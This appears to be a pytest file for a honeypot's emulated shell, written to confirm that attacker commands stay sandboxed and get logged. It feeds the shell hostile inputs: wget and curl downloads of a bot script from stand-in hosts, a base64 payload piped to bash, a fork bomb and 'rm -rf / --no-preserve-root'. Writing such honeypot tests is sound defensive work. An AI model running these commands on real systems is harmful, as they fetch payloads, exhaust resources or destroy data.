"""Robustness / safety tests for the emulated shell.  Run: python -m pytest tests (from repo root)"""
import os
import random
import sys
import time

sys.path.insert(0, os.path.join(os.path.dirname(__file__), "..", "sensor"))

from hp.fakeshell import Shell, ShellCtx, ExitShell  # noqa: E402
from hp.vfs import VFS, build_base  # noqa: E402

BASE = build_base("srv01")


def mk():
    events = []
    ctx = ShellCtx(username="root", hostname="srv01", vfs=VFS(BASE), on_event=lambda k, **f: events.append((k, f)))
    return Shell(ctx), ctx, events


def run(cmd):
    sh, ctx, ev = mk()
    return sh.run_line(cmd), ctx, ev


def test_basic_recon():
    r, _, _ = run("cat /proc/cpuinfo | grep name | wc -l")
    assert r.out.strip() == "4"
    r, _, _ = run("uname -a")
    assert "x86_64" in r.out


def test_download_is_never_performed_but_logged():
    r, _, ev = run("cd /tmp; wget http://198.51.100.1/bot.sh; curl -O https://evil.test/a")
    assert "resolve" in r.out
    kinds = [k for k, _ in ev]
    assert kinds.count("network_attempt") == 2


def test_writes_stay_in_memory():
    r, ctx, _ = run("echo -ne '\\x7f\\x45\\x4c\\x46' > /tmp/x; chmod +x /tmp/x; /tmp/x")
    assert ctx.vfs.get("/tmp/x").data == b"\x7fELF"
    assert "Exec format error" in r.out
    assert not os.path.exists("/tmp/x") or open("/tmp/x", "rb").read() != b"\x7fELF"


def test_script_execution_is_emulated():
    r, _, ev = run("echo 'echo hello' > /tmp/s.sh; sh /tmp/s.sh; echo d2hvYW1p | base64 -d | bash")
    assert "hello" in r.out and "root" in r.out


def test_fork_bomb_and_recursion_are_bounded():
    t = time.time()
    run(":(){ :|:& };:")
    run("echo 'sh /tmp/r' > /tmp/r; sh /tmp/r")
    run("$($($($($($(echo a))))))")
    run("; ".join(["echo x"] * 5000))
    assert time.time() - t < 5


def test_rm_rf_root_does_not_touch_host():
    marker = os.path.abspath(__file__)
    run("rm -rf / --no-preserve-root")
    assert os.path.exists(marker)


def test_exit():
    sh, _, _ = mk()
    try:
        sh.run_line("exit")
        assert False
    except ExitShell:
        pass


def test_fuzz_never_raises():
    rnd = random.Random(1)
    alphabet = list("abc $(){}[]|&;<>`'\"\\\n\t*?~#=-/.0123456789x") + ["wget ", "echo ", "cat ", "sh -c ", "base64 -d", "2>&1", ">>"]
    for _ in range(3000):
        line = "".join(rnd.choice(alphabet) for _ in range(rnd.randint(0, 60)))
        sh, _, _ = mk()
        try:
            r = sh.run_line(line)
        except ExitShell:
            continue
        assert len(r.out) <= 200_000
